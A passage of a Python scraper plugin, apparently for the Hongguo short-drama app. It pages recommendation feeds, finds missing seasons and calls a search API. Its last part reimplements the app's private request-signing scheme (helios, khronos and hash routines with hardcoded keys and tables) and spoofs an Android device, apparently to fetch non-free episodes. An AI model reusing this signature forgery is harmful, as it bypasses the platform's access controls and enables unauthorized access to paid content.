        out = {"list": lst, "page": page,
               "pagecount": page + 1 if (more and lst) else page,
               "limit": max(len(lst), 1), "total": 0}
        if page == 1 and not lst:
            out["msg"] = "暫無觀看歷史"
        return out

    # ---------- 推荐流（bookmall tab） ----------
    def _mx2_feed_first(self, tab):
        data = self._mx2_data(self._mx2_call(
            "/reading/bookapi/bookmall/tab/v2/", {"tab_type": tab, "client_req_type": 1}))
        tab_item = None
        for Y in (data.get("tab_item") or []):
            if isinstance(Y, dict) and _mx2_num(Y.get("tab_type")) == tab:
                tab_item = Y
                break
        cell = None
        for Y in ((tab_item or {}).get("cell_data") or []):
            if not isinstance(Y, dict):
                continue
            inner = Y.get("cell_data")
            if isinstance(inner, list) and any(
                    isinstance(n, dict) and isinstance(n.get("video_data"), list)
                    and n.get("video_data") for n in inner):
                cell = Y
                break
        if not cell:
            raise RuntimeError("推薦流為空")
        feed = {
            "base": {
                "cell_id": text(cell.get("cell_id_str") or cell.get("cell_id")),
                "tab_type": tab,
                "session_id": text((tab_item or {}).get("session_id")),
                "client_template": text((tab_item or {}).get("client_template")),
                "tab_version": text((tab_item or {}).get("tab_version")),
                "version_tag": text((tab_item or {}).get("version_tag")),
                "show_type": text(cell.get("show_type")),
            },
            "offsets": {},
        }
        return {"feed": feed, "list": self._mx2_cells(cell.get("cell_data")),
                "next": _mx2_num(cell.get("next_offset")), "more": True}

    def _mx2_feed_more(self, feed, offset):
        params = dict(feed["base"])
        params["offset"] = offset
        params["client_req_type"] = 2
        data = self._mx2_data(self._mx2_call(
            "/reading/bookapi/bookmall/cell/change/v1/", params))
        if text(data.get("session_id")):
            feed["base"]["session_id"] = text(data.get("session_id"))
        view = data.get("cell_view") if isinstance(data.get("cell_view"), dict) else {}
        cells = view.get("cell_data") if isinstance(view.get("cell_data"), list) \
            else data.get("cell_data")
        return {"list": self._mx2_cells(cells),
                "next": _mx2_num(data.get("next_offset")),
                "more": data.get("has_more") is True or _mx2_num(data.get("has_more")) == 1}

    def _mx2_feed_page(self, tab, page):
        st = getattr(self, "_mx2_feed_state", None)
        if st is None:
            st = self._mx2_feed_state = {}
        if page == 1:
            first = self._mx2_feed_first(tab)
            feed = first["feed"]
        else:
            feed = st.get(tab)
            if not isinstance(feed, dict):
                raise RuntimeError("推薦流需從第一頁開始")
            off = feed.get("offsets", {}).get(page)
            if off is None:
                raise RuntimeError("推薦流需從第一頁開始")
            first = self._mx2_feed_more(feed, off)
        st[tab] = feed
        items = list(first["list"])
        nxt = first["next"]
        more = bool(first.get("more", True) and items) and nxt > 0
        rounds = 0
        # 官方推薦流每塊只給 6 條（偶見 5 條），按每頁 18 條拼滿
        while more and len(items) < _MX2_PAGE and rounds < 8:
            chunk = self._mx2_feed_more(feed, nxt)
            rounds += 1
            items.extend(chunk["list"])
            more = bool(chunk["more"] and chunk["list"]) and chunk["next"] > 0
            nxt = chunk["next"]
        offsets = feed.setdefault("offsets", {})
        if more:
            offsets[page + 1] = nxt
        else:
            offsets.pop(page + 1, None)
        return {"list": items, "page": page, "pagecount": page + 1 if more else page,
                "limit": max(len(items), 1), "total": 0}


def _mx2_install():
    # 用 __dict__ 取原值：staticmethod 被 getattr 取出会退化成普通函数，
    # 挂到实例上就会被当成绑定方法，签名整体错位。
    for _n, _v in list(vars(_Mx2Mixin).items()):
        if _n.startswith("_mx2_"):
            setattr(Spider, _n, _v)

    _orig_init2 = Spider.init

    def init(self, extend=""):
        res = _orig_init2(self, extend)
        ck = tk = ""
        try:
            if isinstance(extend, dict):
                q = extend
            elif isinstance(extend, str) and extend.strip().startswith("{"):
                q = json.loads(extend)
            else:
                q = {}
            ck = text(q.get("cookie") or q.get("sessionid") or q.get("session_id"))
            tk = text(q.get("token") or q.get("x_tt_token"))
            ck = re.sub(r"^cookie\s*:\s*", "", ck, flags=re.I)
            ck = ck.replace("\r", " ").replace("\n", " ").strip()
            if ck and "=" not in ck:
                ck = "sessionid=" + ck
        except Exception:
            ck = tk = ""
        self._mx2_cookie = ck
        self._mx2_token = tk
        self._mx2_feed_state = {}
        self._mx2_state = {}
        return res

    Spider.init = init

    _orig_detail2 = Spider.detailContent

    def detailContent(self, ids):
        t = text(ids[0] if isinstance(ids, (list, tuple)) else ids)
        if t.startswith("account/") or t in ("account", "history"):
            logged = bool(text(getattr(self, "_mx2_cookie", ""))
                          or text(getattr(self, "_mx2_token", "")))
            body = ("當前狀態：%s\n\n" % ("已登入（已載入 cookie / token）"
                                          if logged else "訪客（未登入）")
                    + "外掛無法顯示圖形登入框與簡訊驗證碼，登入資訊請寫在源設定的 ext 裡：\n"
                    + '{\n  "cookie": "sessionid=你的值; uid_tt=...; sid_tt=..."\n}\n\n'
                    + "設定後重新載入源：\n"
                    + "· 「歷史」會列出觀看記錄與看到第幾集\n"
                    + "· 播放時會回報觀看進度到官方帳號\n"
                    + "· 「登出」即清除本次載入的登入資訊")
            title = "歷史" if ("history" in t) else "帳號"
            return {"list": [{"vod_id": t, "vod_name": title, "vod_pic": "",
                              "vod_content": body, "vod_play_from": "",
                              "vod_play_url": ""}]}
        return _orig_detail2(self, ids)

    Spider.detailContent = detailContent

    _orig_action = getattr(Spider, "action", None)

    def action(self, action):
        act = text(action)
        if act in ("login", "import", "status"):
            return {"msg": "外掛不支援圖形登入，請在 ext 設定 cookie / token"}
        if act == "logout":
            self._mx2_cookie = ""
            self._mx2_token = ""
            self._mx2_feed_state = {}
            self._mx2_state = {}
            return {"msg": "已登出"}
        if _orig_action:
            try:
                return _orig_action(self, action)
            except Exception:
                pass
        return {"msg": "無效的操作"}

    Spider.action = action

    _orig_home = Spider.homeContent

    def homeContent(self, filter=False):
        data = {}
        try:
            data = _orig_home(self, filter) or {}
        except Exception:
            data = {}
        try:
            classes, filters = self._mx2_menu()
            data["class"] = classes
            data["filters"] = filters
        except Exception:
            pass
        return data

    Spider.homeContent = homeContent

    _orig_cat2 = Spider.categoryContent

    def categoryContent(self, tid, pg=1, filter=False, extend=None):
        t = text(tid)
        if t in _MX2_CLASS_IDS or t in ("account", "history"):
            try:
                return self._mx2_category(t, pg, extend)
            except Exception as e:
                return {"list": [], "page": 1, "pagecount": 1, "limit": 20, "total": 0,
                        "msg": str(e)}
        return _orig_cat2(self, tid, pg, filter, extend)

    Spider.categoryContent = categoryContent


_mx2_install()



# ===== 显季修复（自 红果显季-修复版.py）：补齐缺失季 =====
def _hg_fetch_sd(sid, timeout=8):
    """单次请求拉详情（不重试），失败返回 {}。"""
    try:
        sd = _hg_series_detail(sid, timeout=timeout, attempts=1)
    except Exception:
        sd = None
    return dict(sd) if isinstance(sd, Mapping) and sd else {}

_HG_SEASON_CACHE = {}

def _hg_season_no(name):
    m = _HG_SEASON_RE.search(name or "")
    if m:
        return _hg_num(m.group(1))
    t = _HG_TAIL_RE.search(name or "")
    if t:
        n = _hg_num(t.group(1))
        return n if 0 < n <= 99 else 0
    # 冒号副标题写法：季号在主标题末尾（第一部没有数字，按第一季处理）
    main, sub = _hg_split_title(name)
    if sub:
        mm = _HG_MAIN_TAIL_RE.search(main)
        if mm:
            n = int(mm.group(1) or mm.group(2) or 0)
            return n if 0 < n <= 99 else 0
    return 0

def _hg_split_title(name):
    """按第一个冒号拆成（主标题, 副标题）；没有冒号时副标题为空串。"""
    raw = (name or u"").strip()
    for sep in (u"：", u":"):
        i = raw.find(sep)
        if 0 < i < len(raw) - 1:
            return raw[:i].strip(), raw[i + 1:].strip()
    return raw, u""

def _hg_probe_kws(base, n, name):
    """缺失季的探测关键词。主标题带季号的写法要按原样拼，只搜基名搜不到。"""
    mn = _hg_main_style(name)
    if mn:
        main, sub = _hg_split_title(name)
        if _HG_MAIN_TAIL_RE.search(main):
            # 手上已是第 N 部（主标题自带数字）：另一部靠基名搜索就能带出来，不必再探
            return []
        return [mn + str(n) + u"：" + sub]
    if _hg_bare_style(name):
        return [base + str(n)]
    return [base + u"第%s季" % _hg_cn(n)]

def _hg_base_name(name):
    raw = (name or u"").strip()
    b = _HG_SEASON_RE.sub(u"", raw).strip(u"：:·-—_ 　")
    if b == raw:
        # 裸数字结尾：剥掉数字再当基名，基名不足 4 个字就不剥（防「重生1980」这类误伤）
        b2 = _HG_TAIL_RE.sub(u"", raw).strip(u"：:·-—_ 　")
        if len(b2) >= 4 and b2 != raw:
            b = b2
    if len(b) < 4:
        return u""
    return b

def _hg_group_id(sd):
    si = sd.get("season_info") if isinstance(sd, dict) else None
    if isinstance(si, dict):
        g = si.get("series_group_id")
        if g:
            return str(g)
    return u""

_HG_TLS = threading.local()

def _hg_session():
    """每线程复用一条 requests 会话：keep-alive + gzip，省握手开销。"""
    ses = getattr(_HG_TLS, "ses", None)
    if ses is None:
        ses = requests.Session()
        ses.trust_env = False
        ses.headers.update({
            "User-Agent": UA,
            "Referer": SITE + "/",
            "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Accept-Encoding": "gzip, deflate",
        })
        _HG_TLS.ses = ses
    return ses

def _hg_fetch_sd(sid, timeout=8):
    """单次请求拉详情（不重试），失败返回 {}。"""
    try:
        r = _hg_session().get(SITE + "/detail?series_id=" + quote(str(sid), safe=u""), timeout=timeout)
        if r.status_code != 200:
            return {}
        j = _router_data(r.text)
        p = ((j.get(u"loaderData") or {}).get(u"detail_page") or {}) if isinstance(j, dict) else {}
        return p.get(u"seriesDetail") or {}
    except Exception:
        return {}

def _hg_sd(sid):
    """单部详情：进程缓存 300s → 磁盘缓存 6h → 网络单次请求。"""
    key = u"sd:" + str(sid)
    hit = _HG_SEASON_CACHE.get(key)
    if hit and time.time() - hit[0] < 300:
        return hit[1]
    sd = _hg_fetch_sd(sid)
    if not sd:
        sd = {}
        _HG_SEASON_CACHE[key] = (time.time() - 240, sd)   # 失败短缓存 60 秒
        return sd
    _HG_SEASON_CACHE[key] = (time.time(), sd)
    return sd

def _hg_candidates(kw, pages=2, deadline=None):
    """站内搜索取候选 (sid, name)，只认 query 参数，看 hasMore 翻页。"""
    out = []
    seen = set()
    for pg in range(1, pages + 1):
        if deadline is not None and time.time() > deadline:
            break
        try:
            d = _search_api(kw, pg) or {}
        except Exception:
            break
        rows = d.get(u"searchList") or []
        for it in rows:
            vd = it.get(u"video_data") if isinstance(it.get(u"video_data"), dict) else it
            sid = str(vd.get(u"series_id") or it.get(u"series_id") or u"")
            if not sid.isdigit() or sid in seen:
                continue
            seen.add(sid)
            out.append((sid, str(it.get(u"name") or vd.get(u"series_title") or u"")))
            if len(out) >= 40:
                return out
        if not d.get(u"hasMore"):
            break
    return out

def _hg_seasons(sid, sd, budget=9.0):
    """真分季：基名搜索一页 + 缺失季定向探测；探测与拉详情同池并发，命中即收敛。"""
    ck = u"season:" + str(sid)
    hit = _HG_SEASON_CACHE.get(ck)
    if hit and time.time() - hit[0] < 900:
        return hit[1]
    gid = _hg_group_id(sd)
    if not gid:
        return [(0, sd)]
    base = _hg_base_name(sd.get("series_name") or u"")
    if not base:
        return [(0, sd)]
    t_end = time.time() + budget
    _nm0 = sd.get("series_name") or u""
    _bare = _hg_bare_style(_nm0)
    # 「反向拿捏2：副标题」这类写法的主标题；非空才值得多探一轮
    _main_ref = _hg_main_style(_nm0)
    known = {(_hg_season_no(_nm0) or 1): str(sid)}
    extra = []
    try:
        for csid, nm in _hg_candidates(base, 1, time.time() + min(3.0, budget)):
            n = _hg_season_no(nm)
            # 同一主标题、没有季号的那一部就是第一部
            if not n and _main_ref and _hg_main_style(nm) == _main_ref:
                n = 1
            if n and n not in known:
                known[n] = csid
            elif not n:
                extra.append(csid)
    except Exception:
        pass
    found = {str(sid): sd}
    pending = {}
    probed = set()
    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
        for cid in list(known.values()) + extra[:1]:
            if cid != str(sid) and cid not in found and cid not in pending:
                pending[ex.submit(_hg_sd, cid)] = (u"detail", cid)
        while pending and time.time() < t_end:
            done = None
            try:
                done, _ = concurrent.futures.wait(list(pending), timeout=0.1,
                                                  return_when=concurrent.futures.FIRST_COMPLETED)
            except Exception:
                break
            for f in done:
                kind, key = pending.pop(f)
                try:
                    val = f.result(timeout=0.1)
                except Exception:
                    val = None
                if kind == u"detail":
                    if val:
                        found[key] = val
                        # 同名诱饵（标题像第 N 季但其实是别的剧）抓进来了：
                        # 释放这一季的名额，让下面的缺口探测重新去找真身
                        if str(key) != str(sid) and _hg_group_id(val) != gid:
                            for _k, _v in list(known.items()):
                                if str(_v) == str(key):
                                    known.pop(_k, None)
                else:
                    for csid, nm in (val or [])[:4]:
                        if _hg_season_no(nm) == key and csid not in found and csid not in known.values():
                            known[key] = csid
                            pending[ex.submit(_hg_sd, csid)] = (u"detail", csid)
                            break
            # 缺失季：1..max+1 里没着落的，补探测（每轮最多 4 个）
            # 已从搜索里认到季号、详情还在路上的，也算有着落，不再重复探同一季
            _ver = set(x for x in known.keys() if x)
            for _k, _d in found.items():
                if _d and (str(_k) == str(sid) or _hg_group_id(_d) == gid):
                    _ver.add(_hg_season_no(_d.get(u"series_name") or u""))
            if (len(probed) < 9 and time.time() < t_end
                    and (len(_ver) >= 2 or _hg_season_no(_nm0) > 0 or bool(_main_ref))):
                mx = max(_ver) if _ver else 1
                for n in [x for x in range(1, mx + 2) if x not in _ver and x not in probed][:4]:
                    probed.add(n)
                    for _kw in _hg_probe_kws(base, n, _nm0):
                        pending[ex.submit(_hg_candidates, _kw, 1,
                                          time.time() + 3)] = (u"probe", n)
    # 收尾补漏：诱饵被剔除后总会留下空洞，按缺的季号再定向探一次（最多 2 个）
    _have = set()
    for _x, _d in found.items():
        if _d and (str(_x) == str(sid) or _hg_group_id(_d) == gid):
            _have.add(_hg_season_no(_d.get(u"series_name") or u""))
    _mx = max(_have) if _have else 1
    _need = [x for x in range(1, _mx + 1) if x not in _have][:2]
    if _need:
        # 两个缺号并发探，不再一个搜完再搜下一个
        _cand = {}
        try:
            _kwjobs = [(kw, _n) for _n in _need for kw in _hg_probe_kws(base, _n, _nm0)]
            with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, len(_kwjobs))) as _ex:
                _fs = {_ex.submit(_hg_candidates, kw, 1, time.time() + 3): _n
                       for kw, _n in _kwjobs}
                for _f in list(_fs):
                    try:
                        _cand[_fs[_f]] = _f.result(timeout=4) or []
                    except Exception:
                        _cand[_fs[_f]] = []
        except Exception:
            _cand = {}
        _jobs = []
        for _n, _cl in _cand.items():
            for _cid, _nm in (_cl or [])[:3]:
                if _hg_season_no(_nm) == _n and _cid not in found:
                    _jobs.append((_n, _cid))
        if _jobs:
            try:
                with concurrent.futures.ThreadPoolExecutor(max_workers=min(4, len(_jobs))) as _ex:
                    _fs2 = {_ex.submit(_hg_sd, _cid): _n for _n, _cid in _jobs}
                    _got = set()
                    for _f in list(_fs2):
                        _n = _fs2[_f]
                        if _n in _got:
                            continue
                        try:
                            _d = _f.result(timeout=5)
                        except Exception:
                            continue
                        if _d and _hg_group_id(_d) == gid:
                            found[str(_d.get("series_id") or "")] = _d
                            _got.add(_n)
            except Exception:
                pass
    seasons = []
    for x, d in found.items():
        if not d:
            continue
        if x != str(sid) and _hg_group_id(d) != gid:
            continue
        seasons.append((_hg_season_no(d.get(u"series_name") or u""), d))
    # 防误判：分集内容与当前剧或已收季高度重叠的（同一部的重复条目）一律剔除
    def _vset(d):
        return set(str(v) for v in (d.get("vid_list") or []))
    _self_v = _vset(sd)
    _uniq = []
    for no, d in seasons:
        v = _vset(d)
        if not v:
            continue
        _is_self = (d is sd) or (str(d.get("series_id") or u"") == str(sid))
        dup = False
        if not _is_self and _self_v:
            small = min(len(v), len(_self_v))
            if small and len(v & _self_v) >= max(1, int(small * 0.5)):
                dup = True
        if not dup:
            for _n2, _d2 in _uniq:
                v2 = _vset(_d2)
                small = min(len(v), len(v2)) if v2 else 0
                if small and len(v & v2) >= max(1, int(small * 0.5)):
                    dup = True
                    break
        if not dup:
            _uniq.append((no, d))
    seasons = _uniq
    if len(seasons) < 2:
        # 凑不出第二部同组剧就保持单线路原样，绝不凭空造季
        _HG_SEASON_CACHE[ck] = (time.time(), [(0, sd)])
        return [(0, sd)]
    seasons.sort(key=lambda t: (t[0] if t[0] else 1))
    if not any((d is sd) or (str(d.get("series_id") or "") == str(sid)) for _n, d in seasons):
        seasons.insert(0, (0, sd))
    _HG_SEASON_CACHE[ck] = (time.time(), seasons)
    return seasons

_HG_SEARCH_PRIMED = [False]

def _search_api(key: str, page: int = 1) -> dict:
    """官网搜索接口 /api/search/result（搜索页已改客户端渲染，SSR 无数据）。

    原来每次搜索都先抓一遍 586KB 的首页拿 ttwid，一部十季剧要搜七八次，
    白花七八个首页请求（实测每次 250~1200ms）。现在复用线程本地 session 直连搜索，
    真的返回空列表时才补一次首页 cookie 重试，且每个进程只补一次。
    """
    empty = {"searchList": [], "totalCount": 0, "totalPages": 1, "hasMore": False}
    params = {"aid": "8662", "query": str(key or ""), "page": str(max(1, int(page or 1)))}

    def _once():
        try:
            r = _hg_session().get(SITE + "/api/search/result", params=params, timeout=8,
                                  headers={"Accept": "application/json, text/plain, */*"})
            if r.status_code != 200:
                return None
            return r.json()
        except Exception:
            return None

    data = _once()
    try:
        if not (isinstance(data, dict) and data.get("searchList")) and not _HG_SEARCH_PRIMED[0]:
            # 极少数情况下上游要 ttwid 才回数据：补一次首页再试（仅一次）
            _HG_SEARCH_PRIMED[0] = True
            try:
                _hg_session().get(SITE + "/", timeout=8)
            except Exception:
                pass
            data = _once()
    except Exception:
        data = data if isinstance(data, dict) else None
    if not isinstance(data, dict):
        return empty
    try:
        rows = data.get("searchList") or []
        if not isinstance(rows, list) or not rows:
            return empty
        try:
            total_pages = int(data.get("totalPages") or 1)
        except Exception:
            total_pages = 1
        try:
            total_count = int(data.get("totalCount") or 0)
        except Exception:
            total_count = 0
        return {
            "searchList": rows,
            "totalCount": total_count,
            "totalPages": max(1, total_pages),
            "hasMore": bool(data.get("hasMore")),
        }
    except Exception:
        return empty



# ===== 红果(2) / 显季-修复版 的 v5 取流栈（原样并入，末端备用）=====
# 2026-11-24 实测该端点对本机设备恒回 HTTP 200 空体，因此只在主链路整体失败后兜底。
# 诊断日志按既有要求不落盘：


def _diag(message: str) -> None:
    return


V5_PLAYER_URL = "https://api5-normal-sinfonlinea.fqnovel.com/novel/player/multi_video_model/player/v1"

V5_PLAYER_UA = "com.phoenix.read/73932 (Linux; U; Android 12; zh_CN_#Hans; PGT-AN10; Build/V417IR;tt-ok/3.12.13.20)"

U32 = 0xFFFFFFFF

U64 = 0xFFFFFFFFFFFFFFFF

def _video_model_v5(video_id: str, config: Mapping[str, Any]) -> dict[str, Any]:
    """v5 播放取流：a 域名 player/v1 + gzip body + x-khronos / x-helios / x-medusa。
    2026-11-24 实测拿到真模型（非免费集 vid=7704580191372201022，HTTP 200 / 24213 字节）。"""
    devices = _device_config(config)
    values = {
        "aid": "8662", "app_name": "novelread", "version_code": "74332",
        "version_name": "7.4.3.32", "channel": "vivo_8662_64",
        "device_platform": "android", "device_type": "PGT-AN10", "os_version": "12",
        "update_version_code": "74332", "device_id": devices["device_id"],
        "iid": devices["install_id"], "ac": "wifi", "os": "android", "ssmix": "a",
        "device_brand": "vivo", "language": "zh", "os_api": "31",
        "manifest_version_code": "74332", "resolution": "1080*2400", "dpi": "480",
        "host_abi": "arm64-v8a", "dragon_device_type": "phone",
        "compliance_status": "0", "need_personal_recommend": "1",
        "player_so_load": "1", "is_android_pad_screen": "0",
    }
    payload = {"biz_param": {"detail_page_version": 0, "device_level": 1,
                             "disable_digg_stat": False, "disable_video_relate_book": True,
                             "dr_scene": "player", "need_all_video_definition": True,
                             "need_mp4_align": False, "use_os_player": False,
                             "use_server_dns": False, "video_platform": 1024},
               "mixed_video_id_map": {"1004": [video_id]}}
    body = json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    packed = gzip.compress(body)
    signed_url, sig_headers = sign_playback_v5(V5_PLAYER_URL, values, packed,
                                               int(time.time() * 1000))
    headers = {"User-Agent": V5_PLAYER_UA, "Content-Encoding": "gzip",
               "Accept": "application/json", "sdk-version": "2",
               "x-tt-request-tag": "t=0;n=0"}
    headers.update(sig_headers)
    _diag("v5 取流请求 vid=%s iid=%s device_id=%s" % (video_id, devices["install_id"], devices["device_id"]))
    response = requests.post(signed_url, headers=headers, data=packed, timeout=30)
    raw = response.content or b""
    _diag("v5 取流响应 HTTP %s len=%d 前200字节=%r" % (response.status_code, len(raw), raw[:200]))
    root = _json_response(response)
    data = (root or {}).get("data") if isinstance(root, Mapping) else None
    if not isinstance(data, Mapping):
        raise HongguoPluginError("video_model 数据为空")
    entry = data.get(video_id)
    if entry is None:
        bucket = data.get("1004")
        if isinstance(bucket, Mapping):
            entry = bucket.get(video_id)
            if entry is None and bucket:
                entry = next(iter(bucket.values()))
    if entry is None:
        entry = data
    raw_model = entry.get("video_model") if isinstance(entry, Mapping) else None
    if isinstance(raw_model, str):
        raw_model = json.loads(raw_model)
    if not isinstance(raw_model, Mapping):
        raise HongguoPluginError("video_model 为空")
    return dict(raw_model)

def _rotl(x, n):
    k = n & 31
    return ((x << k) | (x >> ((32 - k) & 31))) & U32

def _ror(x, n):
    k = n & 31
    return ((x >> k) | (x << ((32 - k) & 31))) & U32

def _le32(x):
    return (x & U32).to_bytes(4, "little")

def _rnd_int32():
    v = int.from_bytes(random.getrandbits(32).to_bytes(4, "little"), "little")
    return v - 0x100000000 if v >= 0x80000000 else v

V5_MAGIC = bytes.fromhex("2d4b4fca49750d433fb5ae2c226dcc56")

V5_LICENSE = "646637794"

V5_FIELD21 = 312

V5_SIGN_KEY = bytes.fromhex("b23c2a470a20d105dc3f8c4438f8272ed46d6c89ffdcdedd5108698d26e9489d")

V5_SBOX = bytes.fromhex(
    "53290fe9e51f316f90f74a7e034d367784ab49237cd0135cdc632c322fd3be0e"
    "2624a417ecd9151a7ff64f60730a87f9445ec6ada2f865d22b696c4188f24c0d"
    "f37b75510b939f6bc2fe6883e68bc8c722181ba0bdb08c9871b50c9a16b46ee"
    "a8eed20ba4b8a14e0fcf1468dbbef05a93e5a9d7dcf06898635c1fd99f5de287a"
    "80c594daaab19b6279fbd75070cb52eb2555c456e39e7839853874e2f0013ac0"
    "b64742d8ca10e4b79c955de8b843ce4ed464a6a72ed508091c92e7b3eedd1e1d"
    "d12afac321618fa3d65f9167c982f43d66a53c6a1997585b346dbf9672ff37cd"
    "bc073b2dae11453304df00815476b2a13fccdb30b957a8acafe1274002485912"
    "38922563e36406d37a24100b7902a028044e218453c2a399199c9d13dc40c55b"
    "a67e502273850ebdc1a2e2188b8f2d9e3cb909b8c46a2a9f4a6dd93007eafa65"
    "b7b3a881aa908cc74f0ad76bbbb58617c37012ca05a469fd44e62eecf1e4272c"
    "e860c0ae5eadf99b20d8f0234174006f3f110d7657d01645d4eff8f71471cbfe"
    "1cb2f52648727bf3c9de55153e031b4d61757db63dbf7782eeafe9018a889136"
    "2fb14759ac32bab03b349aeb5a377c5156be4c8dfbe13a684bda39cf836697c8"
    "94545fe0f2491acea9fc6252f4ff1e0fe72bd2df6e67a7f635e5bcc6d1a5dd95"
    "1d89960887a18eb40c785cdb1f80ed42299333ab98cdd67f316cd54346585dcc"
    "d759fb722789b08807cc0fda293f7e5e1819bb0353517020b31d3d00374952be"
    "a2c421e862040a9ec892a05b266b7a0d0cc316f483b81af39715657ffe32ad8d"
    "e0c13077646035236ee5363e5f900e9a7cf850a81cd9960b6df73317226f99ea"
    "a6fff15cec34acb98246639b918ab2851466a7cdfc4ad1b52c2ae95a58d3734e"
    "47ddd5b7560193f644ef9c408b7dee39b4d6aabf4de761e3252d4c7ba3843187"
    "745d55e6a5db05d42b45caed43c0c5d0b64bfa9d94a4a9d8f2f0e1a108dcfd28"
    "8fd2bc1fc7bd675412138169cb09249875ba3b68cfb11180afae104fc9789571"
    "c6dfce02413886796ae21e3c488cc21b9f423a066c2eabf98e2fdeeb5776e4f5"
    "d09a515ba58cbbab3e37b09fd4f6d9244df80512e84cd7956be301cf64f1429d"
    "58577cc241f3a2c655144f81aaf95a4e108da894b38970561ae9002619fbbac9"
    "1fa922ed202bfc62cb08e0de2a7f3631435f8b47c8a3c563b4db4071ce74c46d"
    "a6fa696a9e282d1e825d663b93bfd56c48dce1884bb10fccea063929f746443f"
    "d830a4232e53da21a1f2d1bdfebc3a02c10a1b8ad31d04fd616590d272ac737e"
    "98eb33af60528716bee78ec0ee8699031177277d9cff32542c67caf5f4459168"
    "1335ae0e178f3409a7803db83892dde5b9b7f0c750e24aef077badd678a09b85"
    "0b84ec1597e4963cb5e675df1c0d6fb618496ecd76c35c798325590c2fb27a5e")

HASH_TABLE = [
    0xebb64faf, 0x07aadcc2, 0xcf3187bf, 0xe01138ff, 0x6d0bfcff, 0x5a30a3be, 0xb41ad638, 0x34180eb8,
    0xf233eb6f, 0xb1a584cc, 0xccc30dc7, 0x47d1db51, 0xd55653de, 0x70a84fa1, 0x57473c12, 0xf76f0288,
    0x2c077f0a, 0xda0dcad0, 0xfbb86f6c, 0xfdc4cf00, 0x688a020d, 0xe676c6a6, 0x8cd6338b, 0x1a3c8d0e,
    0xcce8b06b, 0x6ad0ed0b, 0xa0522717, 0xdc71ac83, 0x2285db71, 0xd5b4dda6, 0x736f8650, 0x6560306c,
    0x617ce2a6, 0xe423417e, 0x0a40e143, 0x544e4032, 0x88dffb2a, 0x716c1ae0, 0x4c467a88, 0x05b23bb3,
    0xe1d0b866, 0xbaa3dcb8, 0xae3374d3, 0xc3381a50, 0x1702f75b, 0xfe6da368, 0xf0b4cf48, 0x4e0ffbb8,
    0x72aad10d, 0x26c53a3d, 0xf2bce0f6, 0xb4557581, 0x4a257fdd, 0x8c3182a2, 0xab0b3b86, 0x3d5dfb14,
    0x4f103634, 0xd37b52d7, 0x444eff16, 0xeb0a33d1, 0x6ca86f6e, 0x0284ba7, 0x08387cfa, 0x5fb37586]

def _sm3(data: bytes) -> bytes:
    return SM3(data).digest()

def helios_v5(khronos: int, license_id: str = V5_LICENSE, rand_value: int = 0) -> str:
    value = rand_value or random.getrandbits(32)
    digest = hashlib.md5(_le32(value) + b"8662").digest()
    keys = b"".join(("%02x" % item).encode() for item in digest)
    words = [int.from_bytes(keys[i:i + 8], "little") for i in range(0, 32, 8)]
    table = [words[0]]
    first, second = words[0], words[1]
    queue = [words[2], words[3]]
    for index in range(0x22):
        value2 = (_ror64(second, 8) + first) & U64
        value2 ^= index
        queue.append(value2)
        value2 = (value2 ^ _ror64(first, 61)) & U64
        table.append(value2)
        first, second = value2, queue.pop(0)
    raw = ("%d-%s-8662" % (khronos, license_id or "1588093228")).encode()
    pad = 16 - len(raw) % 16
    raw += bytes([pad]) * pad
    out = bytearray()
    for off in range(0, len(raw), 16):
        left = int.from_bytes(raw[off:off + 8], "little")
        right = int.from_bytes(raw[off + 8:off + 16], "little")
        for index in range(0x22):
            right = (table[index] ^ ((left + _ror64(right, 8)) & U64)) & U64
            left = (right ^ _ror64(left, 61)) & U64
        out += left.to_bytes(8, "little") + right.to_bytes(8, "little")
    return base64.b64encode(_le32(value) + bytes(out)).decode()

def hash_f13_v5(query_sm3: bytes, body_md5: bytes, ts_bytes: bytes, khronos: int) -> bytes:
    iv_v1 = 0x9d4a97c2
    count_v1 = (iv_v1 + khronos + 1) & 255
    count_v2 = (iv_v1 + khronos) & U32
    tt = [_ror(x, count_v1) for x in HASH_TABLE]
    n0 = (count_v2 + 2) & 7
    seed = [0xfa, 0x45, 0x61, 0xd7]
    pad = bytes((((s | (s << 8)) >> n0) & 255) for s in seed)
    data = query_sm3 + body_md5 + ts_bytes + pad + bytes.fromhex("00000000000001a0")
    di = [0] * ((len(data) // 4) + 112 + 16)
    di_len = 0
    for i in range(0, len(data) - 3, 4):
        di[di_len] = int.from_bytes(data[i:i + 4], "big")
        di_len += 1
    di_0 = di[0]
    for i in range(112):
        di_1 = di[i + 1]
        di_14 = di[i + 14]
        r1 = _rotl(di_1, 14) ^ _rotl(di_1, 25) ^ (di_1 >> 3)
        r2 = _rotl(di_14, 13) ^ _rotl(di_14, 15) ^ (di_14 >> 10)
        di[di_len] = (di_0 + di[i + 9] + r1 + r2) & U32
        di_0 = di_1
        di_len += 1
    init_raw = [0x7aba4fc8, 0x67166507, 0x6403fa00, 0x340f512f,
                984304912, 3005047866, 2874125293, 2152413264]
    init = [_ror(x, count_v2 & 31) for x in init_raw]
    chosen = [96, 1, 3, 4, 0, 6, 5, 2, 0, 7, 7]
    d = list(init)
    for i in range(chosen[0]):
        base = (iv_v1 + i) & U32
        n0v = di[base & 127]
        n1 = ((d[chosen[3]] ^ d[chosen[4]]) & d[chosen[1]]) ^ d[chosen[3]]
        n2 = _rotl(d[chosen[1]], 26) ^ _rotl(d[chosen[1]], 21) ^ _rotl(d[chosen[1]], 7)
        n4 = (n0v + n1 + n2 + tt[base & 63] + d[chosen[5]]) & U32
        n5 = _rotl(d[chosen[2]], 30) ^ _rotl(d[chosen[2]], 19) ^ _rotl(d[chosen[2]], 10)
        n6 = (d[chosen[2]] & d[chosen[6]]) | ((d[chosen[2]] | d[chosen[6]]) & d[chosen[7]])
        n7 = (n5 + n6) & U32
        old = d[chosen[9]]
        last = d[-1]
        d[1:] = d[:-1]
        d[0] = last
        d[chosen[10]] = (n7 + n4) & U32
        d[chosen[8]] = (old + n4) & U32
    ret = bytearray(32)
    for i in range(8):
        ret[i * 4:i * 4 + 4] = ((d[i] + init[i]) & U32).to_bytes(4, "big")
    for i in range(16):
        ret[i] ^= ret[i + 16]
    head = bytes(ret[:16])
    tail = sum_md5(head) | 0x20
    return head + _le32(tail)

class AesV5:
